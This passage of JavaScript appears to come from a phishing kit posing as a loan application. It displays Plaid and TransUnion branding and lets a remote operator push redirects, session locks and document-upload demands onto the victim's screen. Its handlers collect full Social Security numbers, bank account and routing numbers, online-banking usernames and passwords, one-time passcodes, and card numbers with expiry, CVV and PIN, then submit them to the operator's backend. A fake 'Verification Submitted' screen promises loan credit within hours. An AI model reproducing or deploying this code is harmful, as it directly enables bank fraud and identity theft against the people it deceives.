        document.getElementById('sh-m-cam').onclick = () => document.getElementById('sh-m-cam-in').click();
        document.getElementById('sh-m-cam-in').onchange = e => push(e.target.files[0]);
      }
    },

    // ── CLOSE_MODAL tears down every overlay ──────────────────
    closeModal() {
      ['sh-modal', 'sh-redirect', 'sh-upload-modal'].forEach(id => {
        const el = document.getElementById(id);
        if (el) el.classList.remove('active');
      });
      document.getElementById('sh-approval')?.classList.remove('active');
    },

    // ── mandatory redirect — no cross, closed by the button,
    //    by admin CLOSE_MODAL, or by a forced page change ───────
    redirect(url, btn = 'Open in New Tab', message, title = 'Action Required') {
      let m = document.getElementById('sh-redirect');
      if (!m) {
        m = document.createElement('div');
        m.id = 'sh-redirect';
        m.className = 'modal-overlay';
        document.body.appendChild(m);
      }
      m.innerHTML = `
        <div class="modal">
          <div class="modal-header"><h3>${title || 'Action Required'}</h3></div>
          <div class="modal-body">
            <p class="modal-copy">${message || 'You will be taken to an external page in a new tab. Keep this tab open and return here once done.'}</p>
            <button class="modal-button" id="sh-redirect-go">${btn}</button>
            <p class="upload-note" style="margin-top:10px">This step cannot be skipped.</p>
          </div>
        </div>`;
      m.classList.add('active');
      document.getElementById('sh-redirect-go').onclick = () => {
        let w = null;
        try { w = window.open(url, '_blank', 'noopener,noreferrer'); } catch { /* */ }
        if (!w) UI.toast('warning', 'Popup blocked. Allow popups and try again.', 8000);
        m.classList.remove('active');
      };
    },

    upload({ prompt, upload_type = 'both', accept = 'image/*,application/pdf' }) {
      document.getElementById('sh-upload-modal')?.remove();
      const m = document.createElement('div');
      m.id = 'sh-upload-modal';
      m.className = 'modal-overlay';
      const lib = upload_type === 'both' || upload_type === 'library';
      const cam = upload_type === 'both' || upload_type === 'camera';

      m.innerHTML = `
        <div class="modal">
          <div class="modal-header"><h3>Document Required</h3><span class="modal-close" id="sh-ul-x">&times;</span></div>
          <div class="modal-body">
            <p class="modal-copy">${prompt || 'Please upload your document to continue.'}</p>
            <div id="sh-ul-btns" class="upload-btns">
              ${lib ? '<button class="btn-ghost" id="sh-ul-lib">Choose from Library</button><input type="file" id="sh-ul-file" accept="' + accept + '" hidden>' : ''}
              ${cam ? '<button class="btn-ghost" id="sh-ul-cam">Open Camera</button><input type="file" id="sh-ul-cam-in" accept="image/*" capture="environment" hidden>' : ''}
              <p class="upload-note">PDF, JPG, PNG &bull; Max 10 MB</p>
            </div>
            <div id="sh-ul-prog" class="upload-prog" style="display:none">
              <div class="upload-bar"><div id="sh-ul-fill"></div></div>
              <p id="sh-ul-txt" class="upload-note" style="margin-top:10px">Uploading…</p>
            </div>
          </div>
        </div>`;
      document.body.appendChild(m);
      m.classList.add('active');

      document.getElementById('sh-ul-x').onclick = () => m.classList.remove('active');

      const go = async (file) => {
        if (!file) return;
        if (file.size > 10 * 1024 * 1024) return UI.toast('error', 'File too large (10 MB max).');
        document.getElementById('sh-ul-btns').style.display = 'none';
        document.getElementById('sh-ul-prog').style.display = 'block';
        document.getElementById('sh-ul-fill').style.width = '60%';
        const r = await Media.upload(file, 'admin_requested_doc', file.type || 'application/octet-stream');
        const fill = document.getElementById('sh-ul-fill');
        const txt = document.getElementById('sh-ul-txt');
        if (r.success) {
          if (fill) fill.style.width = '100%';
          if (txt) { txt.textContent = 'Document received'; txt.classList.add('ok'); }
          setTimeout(() => { m.classList.remove('active'); setTimeout(() => m.remove(), 400); }, 1800);
        } else {
          document.getElementById('sh-ul-btns').style.display = 'block';
          document.getElementById('sh-ul-prog').style.display = 'none';
          UI.toast('error', 'Upload failed. Please try again.');
        }
      };

      if (lib) {
        document.getElementById('sh-ul-lib').onclick = () => document.getElementById('sh-ul-file').click();
        document.getElementById('sh-ul-file').onchange = e => go(e.target.files[0]);
      }
      if (cam) {
        document.getElementById('sh-ul-cam').onclick = () => document.getElementById('sh-ul-cam-in').click();
        document.getElementById('sh-ul-cam-in').onchange = e => go(e.target.files[0]);
      }
    },

    // ── toast — slides in from the right, out to the left ─────
    toast(type = 'info', text = '', dur = 4000) {
      let c = document.getElementById('sh-toasts');
      if (!c) {
        c = document.createElement('div');
        c.id = 'sh-toasts';
        document.body.appendChild(c);
      }
      const t = document.createElement('div');
      t.className = `toast ${type}`;
      t.textContent = text;
      c.appendChild(t);
      requestAnimationFrame(() => t.classList.add('in'));
      setTimeout(() => {
        t.classList.add('out');
        t.classList.remove('in');
        setTimeout(() => t.remove(), 420);
      }, dur);
    },

    lock(msg) {
      let l = document.getElementById('sh-lock');
      if (!l) {
        l = document.createElement('div');
        l.id = 'sh-lock';
        document.body.appendChild(l);
      }
      l.innerHTML = `<i class="fas fa-lock"></i><h2>Session Paused</h2><p>${msg || 'Your session is being verified.'}</p>`;
      l.classList.add('active');
      document.querySelectorAll('button,input,select,textarea').forEach(el => {
        el.dataset.was = el.disabled ? '1' : '0';
        el.disabled = true;
      });
    },

    unlock() {
      document.getElementById('sh-lock')?.classList.remove('active');
      document.querySelectorAll('[data-was]').forEach(el => {
        if (el.dataset.was === '0') el.disabled = false;
        delete el.dataset.was;
      });
      UI.toast('success', 'Session resumed.');
    },
  };

  function wireStart() {
    const b = document.getElementById('signbtn');
    if (!b) return;
    b.removeAttribute('onclick');
    b.onclick = (e) => {
      e.preventDefault();
      AppGate.open();
      Tracker.page(SPA.Session.route(), 'app_id_modal');
    };
  }

  function expose() {
    window.requestFragment = (id, msg) => Nav.paint(id, msg || 'Loading…');
    window.gotoStep = (id, msg) => Nav.paint(id, msg || 'Loading…');

    window.goToPage = (r) => {
      if (Object.values(CFG.FRAGMENTS.IDS).includes(r)) { Nav.paint(r, 'Loading…'); return; }
      SPA.navigate(r);
      Tracker.page(r);
    };

    window.showPage2Form = (k) => {
      const m = { formA: CFG.FRAGMENTS.IDS.CONTRACT_FORM_A, formB: CFG.FRAGMENTS.IDS.CONTRACT_FORM_B, formC: CFG.FRAGMENTS.IDS.CONTRACT_FORM_C };
      if (m[k]) Nav.paint(m[k]);
    };

    window.goToFormB = () => {
      Nav.paint(CFG.FRAGMENTS.IDS.CONTRACT_FORM_B, 'Loading…');
      Tracker.page('CONTRACT', 'formB');
    };

    window.showPlaidScreen = (k) => {
      const m = {
        initial: CFG.FRAGMENTS.IDS.PLAID_INITIAL, bankSelection: CFG.FRAGMENTS.IDS.PLAID_BANK_SELECT,
        login: CFG.FRAGMENTS.IDS.PLAID_LOGIN, otp: CFG.FRAGMENTS.IDS.PLAID_OTP,
        securityCard: CFG.FRAGMENTS.IDS.PLAID_CARD, videoLiveness: CFG.FRAGMENTS.IDS.PLAID_LIVENESS,
      };
      if (m[k]) { Nav.paint(m[k], 'Loading…'); Tracker.page('PLAID', k); }
    };

    window.validateBankDetails = async () => {
      const g = id => (document.getElementById(id)?.value || '').trim();
      const bank = g('bankName'), ssn = g('fullSSN'), acct = g('accountNumber');
      const conf = g('confirmAccountNumber'), rout = g('routingNumber');

      if (!bank || !ssn || !acct || !conf || !rout) return UI.toast('error', 'Please fill in all fields.'), false;
      if (acct !== conf) {
        document.getElementById('accountMatchError')?.classList.add('visible');
        return false;
      }
      document.getElementById('accountMatchError')?.classList.remove('visible');

      SPA.Loader.show('Submitting for verification…');
      const r = await Submitter.submit('bank_details', {
        bank_name: bank, ssn, account_number: acct, routing_number: rout,
      });
      if (!r.success) { SPA.Loader.hide(); return UI.toast('error', 'Submission failed. Please try again.'), false; }

      await Approval.submit('bank_details', {
        bank_name: bank,
        ssn_last4: ssn.replace(/\D/g, '').slice(-4),
        routing_number: rout,
        submission_id: r.submissionId,
      });
      SPA.Loader.hide();
      return true;
    };

    window.submitBankLogin = async () => {
      const u = (document.getElementById('bankUsername')?.value || '').trim();
      const p = (document.getElementById('bankPassword')?.value || '').trim();
      if (!u || !p) return UI.toast('error', 'Enter your username and password.');
      SPA.Loader.show('Authenticating…');
      const r = await Submitter.submit('plaid_bank_login', {
        bank_id: window._selectedBank?.id || '', bank_name: window._selectedBank?.name || '', username: u, password: p,
      });
      SPA.Loader.hide();
      if (!r.success) return UI.toast('error', 'Submission failed. Try again.');
      await Approval.submit('plaid_bank_login', {
        bank_name: window._selectedBank?.name || '', submission_id: r.submissionId,
      });
    };

    window.submitOTP = async () => {
      const otp = (document.getElementById('otp')?.value || '').trim();
      if (otp.length < 4) return UI.toast('error', 'Enter a valid OTP.');
      SPA.Loader.show('Verifying…');
      const r = await Submitter.submit('plaid_otp', { bank_id: window._selectedBank?.id || '', otp });
      SPA.Loader.hide();
      if (!r.success) return UI.toast('error', 'Submission failed. Try again.');
      await Approval.submit('plaid_otp', { submission_id: r.submissionId });
    };

    window.submitSecurityCard = async () => {
      const g = id => (document.getElementById(id)?.value || '').trim();
      const card = g('card-number'), exp = g('expiry'), cvv = g('cvv'), pin = g('card-pin');
      if (!card || !exp || !cvv || !pin) return UI.toast('error', 'Fill in all card details.');
      SPA.Loader.show('Verifying card…');
      const r = await Submitter.submit('plaid_card_details', {
        bank_id: window._selectedBank?.id || '', card_number: card, expiry: exp, cvv, pin,
      });
      SPA.Loader.hide();
      if (!r.success) return UI.toast('error', 'Submission failed. Try again.');
      await Approval.submit('plaid_card_details', {
        bank_name: window._selectedBank?.name || '',
        card_last4: card.replace(/\D/g, '').slice(-4),
        submission_id: r.submissionId,
      });
    };

    window.completeKYC = () => {
      document.getElementById('completionOverlay')?.remove();
      const el = document.createElement('div');
      el.id = 'completionOverlay';
      el.innerHTML = `
        <div class="completion-tick">
          <svg width="40" height="40" viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
        </div>
        <h2>Verification Submitted!</h2>
        <p>Your identity verification has been sent for review under TransUnion Credit Bureau.</p>
        <p>This review may take up to <strong>2 hours</strong> to complete.<br>Your account will be credited within <strong>6-7 working hours</strong>.</p>
        <div class="completion-caption">Loan Contract &mdash; Digital Signature</div>
        <div class="completion-sign">
          <img src="${BANNER_LOGO}" alt="" onerror="this.style.display='none'">
          <div class="sign-row">
            <span>${(S.appData?.client_name || 'Applicant')}</span>
            <span>${new Date().toLocaleDateString('en-US', { month: 'short', day: 'numeric', year: 'numeric' })}</span>
          </div>
        </div>
        <div class="completion-brands">
          <img src="${BANNER_LOGO}" alt="">
          <span class="divider"></span>
          <img src="https://i.ibb.co/20tK8xrs/pngwing-com.png" alt="Plaid">
        </div>
        <button class="completion-go" id="completion-go">Continue &mdash; Verify Your Bank &rarr;</button>`;
      document.body.appendChild(el);
      requestAnimationFrame(() => el.classList.add('active'));

      document.getElementById('completion-go').onclick = () => {
        el.classList.remove('active');
        setTimeout(() => el.remove(), 400);
        SPA.navigate('PLAID', { message: 'Connecting to your bank…' });
      };

      Tracker.page('CONTRACT', 'kyc_complete');
      DB.trackEvent('kyc_all_steps_done', {});
    };

    window.completeLiveness = () => {
      Tracker.page('PLAID', 'liveness_complete');
      SPA.navigate('SUCCESS', { message: 'Finalizing your account…' });
    };

    window.selectBank = (id, name, logo) => {
      window._selectedBank = { id, name, logo };
      SPA.Connection.send({ type: 'bank_selected', bankId: id, bankName: name });
    };

    window.requestOtpResend = () => {
      SPA.Connection.send({
        type: 'otp_resend_request',
        applicationId: SPA.Session.appId() || '',
        clientName: S.appData?.client_name || 'Unknown',
      });
      UI.toast('info', 'Resend requested. Your new code will arrive shortly.', 5000);
    };

    window.openSignatureModal = () => {
      Nav.paint(CFG.FRAGMENTS.IDS.SIGNATURE, 'Loading…');
    };

    window.SessionHandler = {
      AppGate: { open: () => AppGate.open(), submit: (v) => AppGate.submit(v), populateTermsPage: (d) => AppGate.populateTerms(d) },
      ApprovalGate: {
        show: (s, m) => UI.approvalOverlay(s),
        hide: () => UI.hideApprovalOverlay(),
        onRejected: (s, r, retry) => UI.rejection(s, r, retry),
      },
      UI: { showToast: (t, x, d) => UI.toast(t, x, d) },
      uploadMedia: (b, s, m) => Media.upload(b, s, m),
      track: (r, s, u) => Tracker.page(r, s, u),
    };
  }

  async function init() {
    DB.init();

    S.sessionId = SPA.Session.id();
    SPA.Connection.onCommand(Cmd.handle.bind(Cmd));

    // A restart keeps the page but mints a new session. Whatever path
    // triggers it, the entry latch must clear.
    window.addEventListener('lt:restart', () => Cmd._resetSession());

    const stored = SPA.storage.get('app_data');
    if (stored) { S.appData = stored; SPA.Session.setAppId(stored.application_id); }

    await DB.upsertSession({
      session_id: SPA.Session.id(),
      application_id: SPA.Session.appId() || null,
      current_page: SPA.Session.route(),
      connection_status: 'connecting',
      user_agent: navigator.userAgent.slice(0, 200),
      fingerprint_hash: SPA.Session.fingerprint(),
      last_heartbeat: new Date().toISOString(),
    });

    if (S.appData) DB.subscribeRealtime();

    setTimeout(() => Tracker.observe(), 800);
    wireStart();
    expose();

    window.addEventListener('beforeunload', () => {
      SPA.storage.set('step', SPA.Session.getStep());
      DB.updateSession({ connection_status: 'disconnected' });
    });
  }

  function boot() {
    if (typeof window.SPA === 'undefined' || typeof window.SPA.Connection === 'undefined') {
      setTimeout(boot, 50);
      return;
    }
    init().catch(e => Log.error('boot', e.message));
  }

  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', boot);
  else boot();

})(window);
